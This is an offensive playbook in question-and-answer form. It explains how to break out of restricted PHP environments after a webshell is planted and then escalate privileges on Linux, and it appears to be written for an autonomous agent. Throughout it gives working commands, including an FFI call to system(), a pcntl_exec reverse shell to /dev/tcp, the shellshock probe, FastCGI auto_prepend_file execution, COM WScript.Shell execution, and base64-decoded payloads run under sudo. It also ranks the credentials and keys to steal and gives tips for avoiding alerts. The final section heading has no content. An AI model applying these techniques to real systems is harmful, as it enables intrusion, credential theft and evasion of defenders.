# Privilege Escalation Foothold · disable_functions/Restricted Execution Bypass

### First thing after getting a webshell: figure out "what cage am I locked in"
**Q1**: Just dropped a PHP webshell, `system()` errors out or returns nothing when executed, can't tell if it's a permissions issue or it's disabled — what should I do first?
**A1**: Don't rush into blindly trying exploits. Do a one-minute "environment survey" first: read `phpinfo()`; if you can't get it, print everything out with `ini_get_all()`/`ini_get('disable_functions')`. Focus on five things: the `disable_functions` list, `open_basedir`, `safe_mode` (old versions), PHP version, and SAPI (fpm/cli/apache module/cgi). Rule of thumb: only by knowing the shape of the cage do you know which bar is loose — if command execution is disabled, swap in an execution primitive; if file access is restricted, take the read/write route; if both are disabled, go for in-memory webshells/protocol side.

**Q2**: What if phpinfo won't print and `ini_get` is filtered too?
**A2**: Switch to "behavioral probing": run `function_exists()` against a batch of candidates one by one (`exec/passthru/popen/proc_open/shell_exec/pcntl_exec/mail/imap_open/dl`, etc.), and whitelist the ones that "exist and aren't disabled." This is more truthful than reading config, because some functions aren't disabled in config but are blocked by suhosin or host policy.

**Q3**: How do I quickly determine which executable functions are the "ones that slipped through"?
**A3**: disable_functions is a blacklist, so someone always misses something. Prioritize scanning the easily forgotten ones: `proc_open`, `popen`, `pcntl_exec`, `mail`/`mb_send_mail` (with sendmail -X), `imap_open`, `dl`, `putenv`+`mail`. Hit any one of them and the execution problem is basically solved.

**Q4**: All command execution functions are on the blacklist, not a single one missed — what now (wall-hit pivot)?
**A4**: Abandon the "direct execution" dimension and pivot to three orthogonal routes: (1) file read/write route — use `file_put_contents`/`fopen` to write crontab, write SSH authorized_keys, write another script into the web directory; (2) memory/extension route — LD_PRELOAD hijacking, loading a malicious so, FFI; (3) protocol side — find other services listening on the local host (FastCGI, Redis, MySQL UDF) and bypass PHP to execute directly.

**Q5**: How do I decide which orthogonal route to take first?
**A5**: Look at "minimum dependencies." If `putenv` and any function that can spawn a child process (`mail`/`error_log`) are still alive → try LD_PRELOAD first, lowest cost. If you can write files and know the web root → write a script in another language (Python/Perl CGI). If local port 9000 is open → FastCGI route. Pick the one with the fewest dependencies and hit it first.

**Q6**: None of them work — should I give up or keep going?
**A6**: Record the dimensions already ruled out (all execution functions disabled, no putenv, strict open_basedir, no local services), then go check "is privilege escalation even necessary" — maybe the current www privileges can already read the target data/config/keys, and you don't need a shell at all. Re-check the mission objective before deciding whether to dig deeper.

### With the disable_functions list in hand, how to pick the "ones that slipped through"
**Q1**: I've got the full disable_functions list, dozens of functions — how do I systematically find usable execution primitives?
**A1**: Categorize execution capability into four classes and check each: (1) direct command class `system/exec/passthru/shell_exec/popen/proc_open`; (2) code class `pcntl_exec/pcntl_fork`; (3) side-effect class `mail/mb_send_mail/imap_open/error_log/dl`; (4) extension/memory class FFI, `putenv`+trigger. Admins usually only block the first class; the latter three are often missed entirely.

**Q2**: Even proc_open and popen are blocked on the list — is there still hope?
**A2**: Yes. Check whether `pcntl_exec` is off the list — it's often forgotten, and it can directly execve without going through a shell, one step to the goal. Then check whether `dl()` can dynamically load extensions.

**Q3**: The pcntl family often isn't compiled into fpm environments — how do I confirm?
**A3**: If `function_exists('pcntl_exec')` returns false, the module isn't installed, not disabled — this path is inherently dead, don't waste time. Pivot to "leveraging" functions like `mail`/`imap_open`.

**Q4**: The mail function looks harmless — how can it execute commands?
**A4**: By leveraging the sendmail path. Use `putenv` to set LD_PRELOAD pointing at a malicious so, then call `mail()` to trigger fork/execve loading the so's `__attribute__((constructor))`; the command executes the instant the so is loaded. Rule of thumb: `mail` exists + `putenv` exists + can write the so file — all three present is enough.

**Q5**: putenv is disabled too, so the LD_PRELOAD path is cut — what now (wall-hit pivot)?
**A5**: Pivot to the FFI dimension (PHP 7.4+): if `ffi.enable` isn't disabled, use FFI to directly `cdef`-declare `system`/`execve` and call them, completely bypassing disable_functions, because it goes through the C ABI, not the PHP function table.

**Q6**: FFI is off too and the PHP version is below 7.4 — where else can I pivot?
**A6**: Pivot to the "external services" orthogonal dimension: enumerate listening ports on local `127.0.0.1`, find FastCGI (9000), Redis (6379), MySQL — use PHP's socket/fsockopen (rarely disabled) to talk to them directly and trigger execution.

### open_basedir has me locked inside the web directory
**Q1**: Commands execute, but `open_basedir` restricts me to the web directory and I can't read `/etc/passwd` — how to break out?
**A1**: First distinguish: if command execution already works (system available), `open_basedir` only restricts PHP's file functions, not child processes — just `system('cat /etc/passwd')` bypasses it. Rule of thumb: open_basedir is a PHP-layer sandbox; child processes don't inherit this restriction.

**Q2**: Command execution doesn't work, only PHP file functions are available — how to bypass open_basedir?
**A2**: Use the classic chdir + ini_set combo: `mkdir` to create nested directories, then `chdir('..')` level by level combined with `ini_set('open_basedir','..')` to step out gradually, finally `chdir('/')` to land at root, then reset open_basedir to empty. This is a pure PHP logic bypass, no command execution needed.

**Q3**: The chdir bypass fails — what could be the reason?
**A3**: Newer PHP versions patched some path escapes, or `ini_set` only allows tightening open_basedir, not loosening it. Switch to the `glob://` protocol or `DirectoryIterator`/`SplFileObject`, which can sometimes list directory names outside the restriction (without reading contents — reconnaissance first).

**Q4**: I don't know the exact file path I want to read, and can only list directories — what to do?
**A4**: Use `glob://` wildcards to enumerate the structure, or leverage error output — deliberately include a nonexistent file to make PHP throw the path. Map the directory tree first, locate config files/keys, then read them specifically.

**Q5**: All PHP-side bypasses are blocked by newer versions (wall-hit pivot)?
**A5**: Pivot to the "capability upgrade" dimension: since open_basedir is only a PHP sandbox, find a way to get one command execution and you're rid of it entirely. Go back to the disable_functions bypass routes (LD_PRELOAD/FFI/FastCGI) — get a child process and you're free.

**Q6**: Can't even get command execution, just want to read one specific sensitive file?
**A6**: Pivot to the "detour service" dimension: if the local host has MySQL and the current PHP can connect, use `LOAD_FILE()` or `LOAD DATA` to read files — MySQL's file permissions are independent of open_basedir. Or use SSRF against a local service to read files.

### LD_PRELOAD did nothing — which link in the chain broke
**Q1**: I did `putenv('LD_PRELOAD=/tmp/x.so')` then called `mail()`, but the command didn't execute — how to troubleshoot?
**A1**: Verify link by link. Link one: was the so written successfully and is the path readable (permissions, is open_basedir blocking /tmp). Link two: did the so compile successfully and match the target architecture (x86/x64, glibc version). Link three: did the trigger function actually fork a new process. If any link breaks, there's no output.

**Q2**: How do I confirm the constructor in the so was called?
**A2**: Make the so's constructor do something "observable" — write an evidence file to a readable directory, bounce a connection, touch a file. Only seeing a side effect proves it loaded; no side effect means it was never loaded.

**Q3**: The mail trigger doesn't work — what trigger should I switch to?
**A3**: Plenty of alternatives: `error_log()` also forks when going through sendmail, `mb_send_mail` is the same source, `imap_mail`, and any function that indirectly calls `popen` (some extension functions spawn processes internally). Pick an unblocked one and swap it in.

**Q4**: The target is Alpine or a musl environment, and the glibc so won't load — what to do?
**A4**: Recompile the so to match the target libc. First run `ldd /bin/sh` or read the `/lib` directory to determine the libc type, then compile accordingly. Alpine commonly uses musl — statically compile or cross-compile with musl-gcc.

**Q5**: The mail command doesn't exist at all (minimal container image without sendmail), the whole chain is broken (wall-hit pivot)?
**A5**: Pivot to the "function hijacking" variant — an LD_PRELOAD play that doesn't depend on sendmail: find any hook point that triggers when the PHP main process itself `dlopen`s (extension loading). Or pivot entirely to the FFI/FastCGI/UDF routes — LD_PRELOAD isn't the only solution.

**Q6**: SELinux/AppArmor restricts mmap/execstack and the kernel rejects the so load — what to do?
**A6**: `dmesg` or the audit log will have avc denied records (when you have permission). You can't hard-bypass the policy, so pivot to snapshot analysis — SELinux only blocks fork/execmem for specific domains; only a path that goes through kernel syscalls (e.g. triggering via an existing trusted daemon) has a chance. Or just abandon LD_PRELOAD and go for in-process hijacking (FFI on already-loaded library functions).

### When mail doesn't work, move the LD_PRELOAD trigger elsewhere
**Q1**: The putenv + LD_PRELOAD combo is usable, but sendmail doesn't exist and the mail call spawns no child process — how to trigger?
**A1**: The goal isn't mail itself, it's "make the current process fork/execve a child process once" — only when the child process loads libc does it read LD_PRELOAD. Any PHP function that internally popens or execs is a candidate. Rule of thumb: observing a new process pid appear means success.

**Q2**: What specific "implicit triggers" are there?
**A2**: `error_log()` goes through sendmail when message_type=1; `imap_open` in old versions parses the mailbox string and spawns a child process (and historically had command injection CVEs); the `gnupg_*` family spawns gpg child processes; `ImageMagick`-related functions spawn convert child processes via underlying delegates (same route as ImageTragick).

**Q3**: The target only has the imagick extension installed — can it be used?
**A3**: Yes. Upload/load a malformed image to go through imagick processing, or directly `Imagick::__construct('epi:xxx')` to trigger the delegate. When the whole path has nothing to do with LD_PRELOAD, ImageTragick itself is RCE.

**Q4**: It triggered but the LD_PRELOAD environment variable wasn't inherited by the child process — what to do?
**A4**: Check whether it's a setuid binary — glibc ignores LD_PRELOAD for setuid programs (secure-execution mode). sendmail often has the suid attribute. Switch to a non-setuid target program as the trigger.

**Q5**: All triggers tried and none work — where to pivot next (wall-hit pivot)?
**A5**: Switch to `LD_LIBRARY_PATH` hijacking of system library dependencies (changing the search priority of existing .so files), or use `GCONV_PATH`/`NLSPATH`-style environment variables to hijack glibc's iconv/locale load paths — these are sibling channels in the LD_PRELOAD family, same principle, different variable.

**Q6**: putenv is allowed but only for specific prefixes — what to do?
**A6**: PHP's `safe_mode_allowed_env_vars` or suhosin restricts putenv prefixes. Probe which prefixes are allowed one by one — among LD_, GCONV_, NLS_, not all are necessarily blocked; find the one that slipped through and keep playing.
### One-shot kill path when FFI is not disabled
**Q1**: PHP 7.4+ environment, `ffi.enable` value unknown — how do I determine it and exploit it?
**A1**: First `ini_get('ffi.enable')`: a value of `true` or `1` means it can be used directly in any script; a value of `preload` means it can only be used in preloaded scripts, which generally isn't exploitable; `false`/`0` means it's off. Criterion: the strings true/1/on all count as enabled.
**Q2**: What can FFI do?
**A2**: Call C library functions directly — `FFI::cdef("int system(const char*);", "libc.so.6")->system("id")`. This bypasses the entire disable_functions, because it goes through dlopen+dlsym and never consults the PHP function table.
**Q3**: FFI errors out saying libc.so.6 not found — what then?
**A3**: Change the path. Locate it with `ldconfig -p | grep libc`, or specify `/lib/x86_64-linux-gnu/libc.so.6` (Debian/Ubuntu) or `libc.musl-x86_64.so.1` (Alpine) directly. The second argument to cdef can also be omitted to let FFI search the default libraries.
**Q4**: cdef is allowed but `FFI::load` is restricted — what then?
**A4**: Just use inline cdef; you don't need to load a header file. As long as the declared prototype's signature matches, it can be called — `system/execve/fork/dlopen` all have simple signatures you can write by hand directly.
**Q5**: FFI is fully disabled (preload or false) — where do I pivot when blocked?
**A5**: Pivot to the "extension loading" dimension — if `dl()` is not disabled and `enable_dl=On`, just `dl('malicious.so')` to load a self-made extension, and its MINIT can do whatever it wants. This is FFI's elder predecessor path.
**Q6**: What if dl is disabled too?
**A6**: Pivot to the "external service / memory shell" dimension — give up on breaking out of the cage inside the PHP process, and go with direct FPM connection / FastCGI hitting itself / SSRF gopher hitting Redis UDF. The entire "break out of the PHP sandbox from within PHP" route ends here; switch to an orthogonal route.

### Historical command injection in imap_open-class extension functions
**Q1**: `imap_open` is not in disable_functions and the imap extension is installed — can I exploit it directly?
**A1**: Depends on the PHP version. Before 7.1.x and some 7.2/7.3 builds have a known imap_open argument command injection (in the mailbox argument, passing arguments to the rsh/ssh subprocess via -oProxyCommand or similar). Criterion: if the version matches, there's a chance; if not, treat it as if the function doesn't exist.
**Q2**: How do I quickly determine the exploitation conditions?
**A2**: The trio: (1) `phpversion()` falls in the vulnerable range; (2) `function_exists('imap_open')`; (3) `imap.enable_insecure_rsh` usually needs to be On (some variants don't need it). Satisfy all three and you can build the payload.
**Q3**: No output after triggering — what then?
**A3**: imap_open's injection result generally doesn't echo back directly. Have the injected command write a file to the web directory or make a reverse connection, and observe via side effects — same idea as LD_PRELOAD.
**Q4**: Version matches but it won't work — suspect the distro has backported a patch?
**A4**: Many distros (Debian/Ubuntu/RHEL) backport patches without changing the phpversion string. Check "PHP Extension Build" in `phpinfo()` or the package manager version number, or just observe behavior: send an obvious payload and see whether it gets filtered.
**Q5**: The patch is already in, the imap route is dead — where do I pivot when blocked?
**A5**: Pivot to the same "in-extension command injection" CVE family — historically `PHP-GD`, `ImageMagick delegate`, `Ghostscript delegate`, `ExifTool` and others have all had argument-injection RCEs. See which extensions are installed and look up CVEs accordingly.
**Q6**: None of them are installed, and I still want to solve it at the PHP layer — is that feasible?
**A6**: It's already a stretch. Admit there's no solution at the PHP layer and pivot to the SAPI/middleware layer — back to the orthogonal routes of LD_PRELOAD/FFI/FastCGI/UDF.

### Minimal exploitation when pcntl_exec is not disabled
**Q1**: Enumeration finds `pcntl_exec` exists and is not disabled — how do I land a reverse shell fastest?
**A1**: One line: `pcntl_exec('/bin/bash', ['-c', 'bash -i >& /dev/tcp/A/P 0>&1'])`. It directly execve-replaces the current process, bypassing shell parsing, which is actually more stable. Criterion: after a successful call the current PHP worker gets replaced, fpm automatically pulls a new one, and the connection is yours.
**Q2**: What side effects does replacing the current process have?
**A2**: The HTTP request won't return a response; the connection will hang or 502. In pentesting this is an acceptable cost; if you don't want fpm to behave abnormally, `pcntl_fork` first and then `pcntl_exec` in the child process.
**Q3**: Only pcntl_exec is available but pcntl_fork is disabled — what then?
**A3**: Just accept that the current process gets swallowed. Or use `pcntl_exec('/bin/sh', ['-c', 'nohup ... &'])` to background the command — the process is still replaced but the command has already forked.
**Q4**: pcntl_exec errors with "not enabled" but function_exists returns true?
**A4**: In fpm mode pcntl is often explicitly disabled — the function is registered but refuses at runtime. Check whether the pcntl section in `phpinfo()` says "enabled". If it's truly disabled, treat it as blocked.
**Q5**: Where do I pivot when blocked?
**A5**: pcntl_exec being dead doesn't mean it's over — go back to the "borrow someone else's fork" route of `mail`/`imap_open`/`error_log` + LD_PRELOAD — you don't fork yourself, you borrow someone else's.
**Q6**: The shell that comes back has fpm worker privileges (www-data), which isn't enough — how do I follow up?
**A6**: This is the privilege-escalation entry point, not the end. Immediately do local information gathering (see the later sudo -l/SUID/capabilities/kernel version chain), and at the same time upgrade the tty (see the tty upgrade chain), preparing to take on the next stage of local privilege escalation.

### Apache CGI/mod_php + .htaccess handler swap bypass
**Q1**: Target is Apache + mod_php, disable_functions is strict, but `AllowOverride All` lets me write `.htaccess` into my web directory — what can I do?
**A1**: Change the handler. Write an `.htaccess` that remaps some suffix to another CGI handler (e.g. `AddHandler cgi-script .xxx` or `SetHandler application/x-httpd-cgi`), then upload the corresponding CGI script (Perl/Bash CGI) — this completely bypasses the PHP sandbox, because it goes through a different handler chain.
**Q2**: mod_cgi isn't enabled — what then?
**A2**: Check `Options ExecCGI`. If not enabled, the CGI handler won't take effect. Pivot to trying `AddType application/x-httpd-php .xxx` to see whether a PHP alias suffix is also governed by disable_functions — in the vast majority of cases it's the same global ini, so this route doesn't work.
**Q3**: If I can change the handler to PHP but pair it with `php_admin_value disable_functions ""`, can I directly clear disable_functions?
**A3**: `php_admin_value` only takes effect in httpd.conf/vhost, not in .htaccess. In `.htaccess` you can only use `php_value`, and it can't override admin-class settings. This route usually doesn't work.
**Q4**: In FPM mode php_value in `.htaccess` is completely ineffective — what then?
**A4**: FPM ignores .htaccess's php_value because PHP config is loaded in the FPM pool. This route is inherently dead for FPM. Pivot to seeing whether you can write the FPM pool config (usually no permission).
**Q5**: No permission to write .htaccess or blocked — where do I pivot when blocked?
**A5**: Pivot to the "upload a script in another language" dimension — if the web directory is writable for .py/.pl/.cgi and Apache has the corresponding handler configured (common on shared hosting), just run another language; the PHP sandbox doesn't govern it at all.
**Q6**: The whole site only parses PHP and the handler is locked down, no other options?
**A6**: Admit there's no solution at the handler layer and go back to the orthogonal routes of LD_PRELOAD/FFI/direct FPM connection. Or pivot to "poisoning existing PHP files" — find the existing include logic and write a memory shell to try loosening disable_functions with ini_set (admin-class can't be changed, but ini_restore can sometimes reset it).

### Direct connection to local PHP-FPM to bypass disable_functions
**Q1**: fpm listens on local port 9000 or a unix socket, the current PHP process can connect — why does a direct connection bypass disable_functions?
**A1**: disable_functions is determined by each PHP process reading its own php.ini. If there's another fpm pool on the machine (say, for another site) whose ini isn't as strict, connect to it directly and run our PHP code, using that other disable_functions. Criterion: get an fpm pool with nothing disabled and you win.
**Q2**: There's only one fpm pool with an identical ini — is a direct connection still useful?
**A2**: There's another trick: the FastCGI protocol allows overriding certain ini items at request granularity via the `PHP_ADMIN_VALUE` environment variable. Although `disable_functions` is PHP_INI_SYSTEM and can't be changed, `open_basedir` and `auto_prepend_file` can — via `PHP_VALUE=auto_prepend_file=/proc/self/environ` or pointing to any local file as the preload script, directly triggering file-inclusion RCE.
**Q3**: The fpm port isn't reachable locally, only a unix socket — what then?
**A3**: Use `stream_socket_client('unix:///path/to/fpm.sock')` — same connection. Criterion: once you find the socket path (commonly /run/php/php-fpm.sock or similar), it's no different from tcp.
**Q4**: fpm has listen.allowed_clients or security.limit_extensions restrictions?
**A4**: `allowed_clients` only applies to tcp; unix sockets rely on file permissions. If the socket belongs to the www-data group and we can read/write it, connect directly. `security.limit_extensions` restricts processing to .php only — point `auto_prepend_file` at any path, then request an existing .php to trigger it.
**Q5**: FPM isn't running at all, only mod_php — where do I pivot when blocked?
**A5**: Switch to orthogonal routes: back to LD_PRELOAD/FFI/UDF. Or find other interpreter services on the machine (Node, Python WSGI over socket).
**Q6**: FPM connects but the request returns empty/times out — how do I troubleshoot?
**A6**: The FastCGI protocol packet is malformed (common: SCRIPT_FILENAME path doesn't exist, CONTENT_LENGTH inconsistent). Use an existing fpm client library or verify byte-by-byte against the protocol; or let the log side tell you — first request a known-existing .php to confirm the protocol works, then layer on auto_prepend_file.

### disable_functions on Windows PHP - the COM channel
**Q1**: Target is Windows + PHP, common disable_functions are all blocked — what Windows-specific tricks are left?
**A1**: Check whether the `com_dotnet` extension is enabled. If `class_exists('COM')` is true, you can directly `new COM("WScript.Shell")->exec("cmd /c ...")` — go out through a COM object, never consulting disable_functions. Criterion: COM is off by default in CLI, often enabled in fpm/apache, so you can test directly.
**Q2**: WScript.Shell is blocked by EDR — what then?
**A2**: Switch COM objects: `Shell.Application`, `MSScriptControl.ScriptControl` (requires Windows Script installed), `InternetExplorer.Application` (old systems). Or go through WMI: `new COM("winmgmts://")` calling `Win32_Process::Create`.
**Q3**: com_dotnet isn't enabled either — what tricks remain?
**A3**: Check `.NET` COM — the `DOTNET` class (requires the com_dotnet extension) can instantiate .NET assemblies and run C# code directly. Or look at Windows-specific functions like `w32api_register_function` (old extension, rare).
**Q4**: All Windows COM routes are dead, and LD_PRELOAD is Linux-only — where do I pivot when blocked?
**A4**: Pivot to "direct FPM connection" or "file writing" — on Windows, writing a scheduled task (schtasks) requires command execution, but writing a .lnk or .bat to the startup directory only requires file-write permission; or write the IIS handler mapping (web.config) to enable CGI/ISAPI and bring in another interpreter.
**A5**: Does a Windows equivalent of the LD_PRELOAD idea exist?
**A5**: It exists but is harder — the `AppInit_DLLs` registry key, DLL side-loading. Both require registry write permission or system directory write permission, which is hard to achieve inside the PHP sandbox.
**Q6**: I just want the data — do I have to escalate privileges?
**A6**: In Windows environments the IIS AppPool identity often has fairly broad read permissions — first enumerate `whoami /priv`, access `inetpub`/logs/web.config — many times that's enough to get the target without privilege escalation.
### dl() Dynamic Extension Loading Bypass
**Q1**: I see `dl` isn't in disable_functions — can I just call `dl('malicious.so')` directly?
**A1**: You still need to check `ini_get('enable_dl')`. Old PHP defaults to On; newer versions or fpm are usually Off. Both conditions must be satisfied simultaneously.
**Q2**: enable_dl=On but dl only allows loading from extension_dir — what then?
**A2**: Read `ini_get('extension_dir')` to get the path. If it's writable (usually permissions aren't sufficient), drop a self-made extension in there; if not writable, move to the next route.
**Q3**: What's the least-effort way to build a self-made extension?
**A3**: Write a minimal zend_module_entry, call system() in MINIT and you're done — no need to register any PHP functions; loading equals execution. GCC cross-compile to the target architecture and the API number matching the PHP version.
**Q4**: I don't know the API number for the PHP version, and blind compilation has a high load-failure rate — what to do?
**A4**: First probe with `phpversion()` + `PHP_ZTS` + `ZEND_MODULE_API_NO`, write a script to read the headers of already-installed extensions from `get_loaded_extensions()` and reverse-engineer it. Or use a ready-made fuzzed extension — precompile a batch for multiple API versions (different PHP versions map to different .so files) and pick the matching one.
**Q5**: dl refuses to load (signature/whitelist), blocked — where to turn?
**A5**: Switch to FFI or LD_PRELOAD — they don't go through the PHP extension loading path and aren't subject to dl restrictions. Or pivot to direct FPM connection.
**Q6**: All extension-type routes are dead, only file read/write remains — what else can be done?
**A6**: Write to crontab / SSH authorized_keys / legitimate sub-files in sudoers.d (often no permission), or poison config files read by the web service — usually you can already grab static credentials, keys, db connection strings without needing a shell.

### When to Deploy PHP GC UAF / Memory Corruption exp
**Q1**: Under what circumstances should you consider a PHP memory corruption vulnerability (like GC UAF class) to bypass disable_functions?
**A1**: Absolutely the last step. Prerequisites: no file write permission, no extension loading, no FFI, no direct FPM connection, and the PHP version hits a known exp and allows running arbitrary PHP code. Criteria: high cost, poor stability, heavily affected by different opcache states.
**Q2**: Why aren't these exps the first choice?
**A2**: Most depend on the specific PHP version, ZTS/NTS, opcache, memory allocator state; failure rate is high, and failure may crash the fpm worker and trigger alerts. If other bypass paths work, don't use it.
**Q3**: Decided to use it — how to reduce risk?
**A3**: First use `pcntl_fork` (if available) to run the exp in a child process, so a worker crash doesn't affect the main one. Or find a scenario where a one-shot request exits immediately. Before executing, map out the PHP version, whether opcache is on, whether jit is enabled, and pick the corresponding variant.
**Q4**: Fired several times, all SIGSEGV, no success — continue or retreat?
**A4**: Retreat. SIGSEGV goes into logs; consecutive crashes are the strongest IoC. Switch back to searching for missed paths (re-enumerate function_exists, re-check ini_get_all to see whether `open_basedir`/`ffi.enable`/`disable_functions` were misread).
**Q5**: Target has opcache on and precompiled, exp can't fire, blocked — where to turn?
**A5**: Accept this path is sealed, return to "carry on with the status quo" — give up escalating to root, use current PHP permissions for deep information gathering (read everything readable, try connecting to local services).
**Q6**: If the exp succeeds, should I clean up afterward?
**A6**: Clean up the polluted opcache entries, avoid leaving debug prints. A successful exp often means memory is already corrupted; running normal code afterward on the same worker may be unstable — after one persistence step, switch to a new worker.

### Intelligence Gathering Pivot When Only File Read, No Execution
**Q1**: PHP sandbox is so strict it's hopeless, only file read capability like `file_get_contents`/`include` — what should I pivot to?
**A1**: Accept that the execution dimension is sealed, treat the current foothold as a "read primitive" and maximize it. Switch the goal to "use file read capability to get data" rather than "must get a shell". Criteria: many tasks (grabbing credentials, config, db data) don't need root.
**Q2**: In what priority should I read files?
**A2**: High to low: (1) application config (.env, config/database.php, settings.py, application.yml) to get DB/cloud credentials; (2) private keys (~/.ssh/id_rsa, /etc/ssl/private); (3) command history (~/.bash_history, ~/.mysql_history); (4) system credentials (/etc/shadow if permitted, /var/lib/mysql/mysql/user.MYD).
**Q3**: open_basedir only allows reading the web directory — what then?
**A3**: First use the earlier chdir/glob bypass route to expand scope. If you can't break out, read only the config inside web — modern app configs almost always contain DB credentials and API keys; a single point is enough for lateral movement.
**Q4**: Got DB credentials but no external network — what can I do?
**A4**: Connect to the DB directly with PHP (`mysqli`/`pgsql` usually not disabled), query sensitive tables — user tables, orders, key tables. DBs often have admin hashes for direct lateral movement to the application-layer admin.
**Q5**: All configs read are empty/encrypted, blocked — where to turn?
**A5**: Pivot to "runtime memory" — read `/proc/self/environ` for the current process environment variables (often contain keys), read `/proc/*/cmdline` for other processes' startup args (often leak passwords), read `/proc/net/tcp` to map internal network connections. These are the highest value in the read-only dimension.
**Q6**: /proc is also blocked by open_basedir?
**A6**: /proc is a virtual fs; open_basedir is path-prefix matching, so if `/proc/self` is allowed you can read part of it. If completely blocked, accept that information gathering has also hit its ceiling, report what's collected and let the agent decide whether to go lateral or wrap up.

### shellshock-class CGI Environment Variable Injection
**Q1**: Target is CGI mode (not fpm/mod_php), stuffing a payload into User-Agent executes it — what's going on?
**A1**: The shellshock family (CVE-2014-6271 and variants). CGI writes HTTP headers into environment variables; bash parses function definitions and executes the trailing command. Criteria: target bash version is old (unpatched before 4.3) and the CGI handler is a bash script or a perl/php CGI that invokes bash.
**Q2**: How to quickly determine if the target is exploitable?
**A2**: Probe with the marker `() { :;}; echo x` stuffed into User-Agent, watch the response or logs. If `x` appears in the response body or headers, it's a hit. Criteria: any echo of the raw injected string in a returned packet means hit.
**Q3**: Hit but only echo comes back, no shell?
**A3**: Change the command to a reverse shell or write authorized_keys. shellshock is directly root (if CGI runs as root) or the apache user; once you have it, go lateral immediately.
**Q4**: bash is already patched but CGI remains — any other tricks?
**A4**: Check whether the perl/python CGI has command injection parameters or environment variables. This ancient CGI architecture has a pile of parameter injection cases historically — grab URL params, Cookie, UA and test each one.
**Q5**: shellshock/CGI all dead, blocked — where to turn?
**A5**: Pivot to the normal web vulnerability dimension — CGI apps tend to be old, with a larger SQLi/file inclusion/deserialization surface. CGI is a hint that "this target is old"; scanning the whole site for application-layer vulns gives a higher return.
**Q6**: Broke through but the landed shell has no tty — how to carry on?
**A6**: See the tty upgrade chain. A CGI reverse shell inherently has no tty; immediately start a pty with python -c pty.spawn or script /dev/null, otherwise sudo/su won't work.

### rbash / lshell-class Restricted Shell Escape
**Q1**: SSH or su in and find it's rbash (restricted bash), many commands unusable — how to escape?
**A1**: First figure out the restriction type. Common rbash restrictions: can't cd, can't change PATH, can't redirect, can't use commands with /. Use `echo *`, `compgen -c` to list available commands, use `which -a` to explore. Criteria: finding one executable command that can spawn a subshell is enough.
**Q2**: vi/vim is available — how to escape?
**A2**: Classic `:set shell=/bin/sh` then `:shell`, or `:!sh`. The subshell spawned by vi doesn't inherit rbash restrictions. Same for less/more — type `!sh`. GTFObins has the complete list.
**Q3**: Only a few whitelisted commands, none of the "versatile" ones like vi/less/find/awk?
**A3**: Look for ones with -exec or embedded lua/python: tar --checkpoint-action, find -exec, awk BEGIN system(), python -c, perl -e, gdb, even nmap --interactive (old versions). Anything that allows spawning a subprocess or loading a script can escape.
**Q4**: Whitelist so strict there's no usable command — what then?
**A4**: Attack the SSH parameters — on reconnect use `ssh user@host -t 'bash --noprofile --norc'` or `-o ProxyCommand` etc.; rbash restricts after the shell starts, so whether you can specify another startup command to bypass depends on sshd's ForceCommand config.
**Q5**: ForceCommand locks it down, can't change shell, blocked — where to turn?
**A5**: Pivot to the "file" dimension — if SFTP isn't disabled, you can read/write the user directory, directly modify `~/.bashrc`/`~/.profile`/`~/.ssh/rc`, which will execute as normal bash on next login (some rbash configs remain restricted on next login, but injecting a script that runs once before the shell starts is enough).
**Q6**: SFTP also disabled, everything sealed — what to do?
**A6**: Accept this account dimension is sealed, return to "what can this account do" — rbash often gives ops a read-only account, dedicated to viewing logs/running specific reports; think about whether the task is this kind of info that can be achieved.

### sudo -l Has NOPASSWD Entries - GTFObins Approach
**Q1**: Run `sudo -l` and see a few NOPASSWD-allowed commands — how to systematically judge which can escalate?
**A1**: Drop each into the GTFObins mental lookup table (the agent should have this table's patterns built in). Core question: can the command be induced to do one of the following — spawn a subshell, read arbitrary files (as root), write arbitrary files, load arbitrary shared libraries. Hitting any one means escalation is feasible.
**Q2**: The command has a GTFObins entry but needs interaction (like vim :shell), and the SSH reverse shell has no tty — what then?
**A2**: First upgrade the tty (python pty.spawn + stty raw + manually set rows/cols), then take the interactive path. This is a common pitfall in sudo escalation.
**Q3**: The command is a custom script (like `/opt/tool/run.sh`), not in GTFObins — how to analyze?
**A3**: Read the script (may need root to read; check permissions first). Look for injection points: does it call a shell and concatenate arguments, does it source a writable file, does it exec a command with controllable PATH. Each is an escalation vector.
**Q4**: The command looks safe (like sudo /bin/cat only allows reading files) — really no hope?
**A4**: There's hope. /bin/cat as root reads /etc/shadow → offline hash cracking. /bin/tar as root reads arbitrary files → same. GTFObins' "File read" category is exactly for this; even without a shell you can go lateral.
**Q5**: The command has argument whitelist validation (can't pass -exec etc.), blocked — where to turn?
**A5**: Attack the validation itself — see if it's a simple grep -v -e "dangerous args", whether you can bypass via environment variables, aliases, script wrappers. Or check whether sudoers uses wildcards (`sudo /bin/cmd *`); wildcards often allow splicing arguments into other options.
**Q6**: Not a single NOPASSWD works — where to turn next?
**A6**: Pivot to the orthogonal routes of SUID/capabilities/cron/kernel exp. sudo is just one line of Linux escalation, not the only one.
### NOPASSWD commands strict but parameter-passable - environment variable/argument injection
**Q1**: sudoers has `NOPASSWD: /usr/bin/prog arg1 arg2 *`, the trailing wildcard allows appending arguments, how to exploit?
**A1**: Look at prog's argument parsing. Appending `--config=/attacker.conf` or `-o loadmodule=/attacker.so`-style options controls behavior if parsed. Or append shell metacharacters—sudo itself doesn't parse shell but the wildcard is sometimes expanded by the shell into multiple arguments, changing meaning.
**Q2**: sudoers uses `env_keep+=` or `Defaults !env_reset`, can you escalate via environment variables?
**A2**: Yes. If LD_PRELOAD/LD_LIBRARY_PATH/PYTHONPATH/PERL5LIB are in env_keep, and the permitted command is written in those languages, you take over directly. Criterion: the env section of `sudo -l` output shows the keep entries.
**Q3**: The command is a shell script and calls subcommands via relative paths, is PATH preserved?
**A3**: If PATH is in env_keep (or secure_path isn't set), write a same-named malicious command into a directory prepended to the current PATH, executed as root. This is the classic PATH hijack.
**Q4**: `secure_path` is set and env_reset is strict, what now?
**A4**: Switch to wildcard argument injection—find whether the permitted command has `-i include`, `-e exec`, `-p pluginfile`, `--load`-style options that can load external code. Almost all writable scripting-language interpreters in GTFObins have them.
**Q5**: Command argument validation + env_reset + secure_path all strict, walled off—where to turn?
**A5**: Switch to "the command's own vulnerabilities"—if it's a custom setuid/sudo-permitted binary, analyze the binary (strings, objdump) to find stack overflow/command concatenation/race conditions. Or abandon sudo entirely and go SUID/cap/kernel.
**Q6**: The target machine can't reach the internet to download a payload, what to do?
**A6**: Inline a base64 payload directly into the sudo arguments, or use `bash -c "$(echo B64|base64 -d)"`. Anyway, inside a shell that sudo permits running you can do anything, no need to download.

### SUID binary triage and prioritization
